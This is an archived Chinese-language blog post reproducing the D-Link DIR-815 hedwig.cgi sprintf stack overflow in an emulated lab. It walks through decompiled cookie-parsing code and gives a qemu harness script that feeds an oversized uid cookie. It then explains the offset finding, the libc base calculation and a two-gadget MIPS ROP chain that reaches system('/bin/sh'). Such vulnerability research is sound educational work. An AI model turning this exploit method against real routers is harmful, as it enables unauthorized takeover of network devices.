---
title: Dlink-DIR815溢出漏洞复现
author: 1uckyc
blog_name: 1uckyc's blog
blog_url: https://1uckyc.github.io/
source_url: https://1uckyc.github.io/2024/02/25/Dlink-DIR815%E6%BA%A2%E5%87%BA%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0
published_at: '2024-02-25'
archived_at: '2027-01-01'
category: 04-vuln-research
tags:
- iot
summary: DIR-815溢出漏洞复现hedwig.cgi中sprintf的溢出漏洞，对于uid长度没有进行检测
license: 版权归原作者所有
content_hash: sha256:996aaf442d7df469be5d68f986c64571ca1f7aec3bddd8f2d8028fa4bfe9c9c5
---

> **原文标题**：Dlink-DIR815溢出漏洞复现
> **作者 / 博客**：1uckyc（[1uckyc's blog](https://1uckyc.github.io/)）
> **原文链接**：<https://1uckyc.github.io/2024/02/25/Dlink-DIR815%E6%BA%A2%E5%87%BA%E6%BC%8F%E6%B4%9E%E5%A4%8D%E7%8E%B0>
> **发布日期**：2024-02-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### DIR-815溢出漏洞复现

hedwig.cgi中sprintf的溢出漏洞，对于uid长度没有进行检测

###### 漏洞利用分析

据漏洞信息漏洞是出现在hedwig.cgi中，hedwig.cgi是指向./htdocs/cgibin的符号链接

![](./images/01.webp)

漏洞点主要就是下图中的spriintf没有对string大小进行限制，而v27只有1024大小，所以会造成溢出漏洞

![](./images/02.webp)

![](./images/03.webp)

这里主要分析一下sess_get_uid函数干了什么

```c
while ( 1 )
{
    cookie_1_idx0 = *cookie_1;
    if ( !*cookie_1 )
        break;
    if ( v6 == 1 )
        goto LABEL_11;
    if ( v6 < 2 )
    {
        if ( cookie_1_idx0 == ' ' )
            goto LABEL_18;
        sobj_free(v2);                            // sobj[5]!= 0 才会free 但前面默认是0
        sobj_free(v4);
        LABEL_11:
        if ( cookie_1_idx0 == ';' )
        {
            v6 = 0;
        }
        else
        {
            v6 = 2;                                 // cookie存在且 不为空格和分号
            if ( cookie_1_idx0 != '=' )             // 遇到等号时 v6=2
            {
                sobj_add_char(v2, cookie_1_idx0);     // 遇到=前 存入到v2中
                v6 = 1;
            }
        }
        goto LABEL_18;
    }
    if ( v6 == 2 )                              // 遇到等号
    {
        if ( cookie_1_idx0 == ';' )               // 直到 分号
        {
            v6 = 3;
            goto LABEL_18;
        }
        sobj_add_char(v4, *cookie_1++);           // 遇到=后 存入到v4 直到遇到 ；
    }
    else
    {
        v6 = 0;
        if ( !sobj_strcmp(v2, "uid") )            // =前为 uid 结束循环
            goto LABEL_21;
        LABEL_18:
        ++cookie_1;                               // 继续判断下一位
    }
}                                             // while循环部分
if ( !sobj_strcmp(v2, "uid") )
{
    LABEL_21:
    string = sobj_get_string(v4);
    goto LABEL_22;
}
LABEL_27:
string = getenv("REMOTE_ADDR");               // 客户端ip
LABEL_22:
sobj_add_string(a1, string);
if ( v2 )
    sobj_del(v2);
if ( v4 )
    sobj_del(v4);
```

首先会进入这里，遇到 = 前会把cookie的内容存到v2中，v6=1

![](./images/04.webp)

然后继续下一位判断

![](./images/05.webp)

遇到 = 后v6=2 进入到

![](./images/06.webp)

直到 ； 会结束，在遇到；前将cookie存到v4中，直到遇到； v6=3

![](./images/07.webp)

然后v6=0，会去判断v2 (等号前部分) 是不是uid，如果不是则继续判断剩下cookie部分；
是uid则获取地址给到string，再传给a1（sess_get_uid的参数）

![](./images/08.webp)

sobj_get_strin

![](./images/09.webp)

sobj_add_string

![](./images/10.webp)

结束sess_get_uid（v4），可以发现没有对v4或string进行检测，也就造成了sprintf的溢出

![](./images/11.webp)

###### 漏洞测试

为了程序能够成功执行，还需要设定几个环境变量，这里暂时只考虑执行到sess_get_uid函数前的环境变量

![](./images/12.webp)

![](./images/13.webp)

这里也是根据网上其他师傅写的sh脚本，（sudo -E 就是执行时加环境变量）

```sh
#!/bin/bash
test=$(python -c "print 'uid='+open('payload','r').read()")

LEN=$(echo -n "$test" | wc -c)
PORT="1234"
cp $(which qemu-mipsel-static) ./qemu
chmod +x ./qemu
sudo chroot . ./qemu -E CONTENT_LENGTH=$LEN  -E REQUEST_METHOD="POST" -E HTTP_COOKIE=$test -E REQUEST_URL="/hedwig.cgi" -E REMOTE_ADDR="127.0.0.1" -g $PORT /htdocs/web/hedwig.cgi
rm -f ./qemu
```

执行后就可以发现成功溢出了，然后我们就需要确定偏移构造payload

![](./images/14.webp)

通过测试的payload就可以测出溢出的偏移，并且可以发现我们不止可控制ra，还有s0~s7

![](./images/15.webp)

![](./images/16.webp)

###### 构造payload

不知道为什么我vmmap看不到libc的基地址，可能没有载入qemu的内存映射？

![](./images/17.webp)

将libuClibc文件拖入ida找到sprintf地址为0x0002DA70
在程序运行中找到sprintf地址为0x7f765a70，使用libc基地址为0x7f765a70-0x0002DA70=0x7f738000
然后就是去找可利用的gadget，可以使用ROPgadget，不过用起来体验不是很好，可以将找到的内容放入到文本中再去找相关寄存器
可以使用ida的mipsrop插件 mipsrop.find(“”) 来找需要的gadget
第一个gadget：为了执行system(‘/bin/sh’)，需要控制第一个参数即a0，因为mips的分支延迟效应，所以跳转后的第一条指令也是会被执行的，sp+0x14c-0x13c和s0是我们可控的，利用这个gadget我们便可以控制a0，且继续控制程序流

![](./images/18.webp)

第二个gadget：因为sprintf会被\x00截断，而system地址为libuc_base + 0x53200，所以这里我们输入system_adr-1，利用该gadget去+1，且s5也是可控

![](./images/19.webp)

即ra=gadget2 —> 使s0 (system-1) +1 并ja到 gadget1 —> 使a0=/bin/sh，并ja到system

![](./images/20.webp)

在执行时会报如下错，手动添加文件即可

![](./images/21.webp)

可以看到我们成功执行到了system(/bin/sh)，但是因为我们是qemu的用户模式模拟的，在system中的fork()函数会失败

![](./images/22.webp)

quem系统模式：
<https://bbs.kanxue.com/thread-272318.htm#msg_header_h2_4>
